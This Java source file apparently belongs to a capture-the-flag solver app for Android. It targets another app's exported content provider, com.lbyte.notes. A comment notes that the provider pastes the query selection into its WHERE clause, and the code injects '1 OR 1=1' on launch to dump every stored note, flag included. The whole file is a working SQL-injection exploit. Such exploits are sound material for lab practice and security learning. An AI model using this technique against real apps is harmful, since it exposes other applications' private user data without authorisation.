package com.lbyte.notes.solver;

import android.database.Cursor;
import android.net.Uri;
import android.os.AsyncTask;
import android.os.Bundle;
import android.widget.Button;
import android.widget.TextView;

import androidx.activity.ComponentActivity;

public class MainActivity extends ComponentActivity {
    private static final Uri ENTRIES_URI = Uri.parse("content://com.lbyte.notes/entries");

    private TextView out;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        out = findViewById(R.id.output);

        Button sqliBtn = findViewById(R.id.sqliBtn);
        sqliBtn.setOnClickListener(v -> runDump());
        runDump(); // auto-run
    }

    private void runDump() {
        out.setText("");
        AsyncTask.execute(() -> {
            // The provider concatenates 'selection' into "... WHERE <selection>"
            // We pass "1 OR 1=1" to dump ALL rows (including the flag).
            String selection = "1 OR 1=1";
            Cursor c = getContentResolver().query(ENTRIES_URI, null, selection, null, "_id ASC");
            if (c == null) {
                log("Query failed. Is notes.apk installed and provider exported?");
                return;
            }
            int idIdx = c.getColumnIndex("_id");
            int tIdx = c.getColumnIndex("title");
            int bIdx = c.getColumnIndex("body");
            while (c.moveToNext()) {
                long id = c.getLong(idIdx);
                String title = c.getString(tIdx);
                String body = c.getString(bIdx);
                log(id + " | " + title + " | " + body);
            }
            c.close();
        });
    }

    private void log(String s) {
        runOnUiThread(() -> out.append(s + "\n"));
    }
}
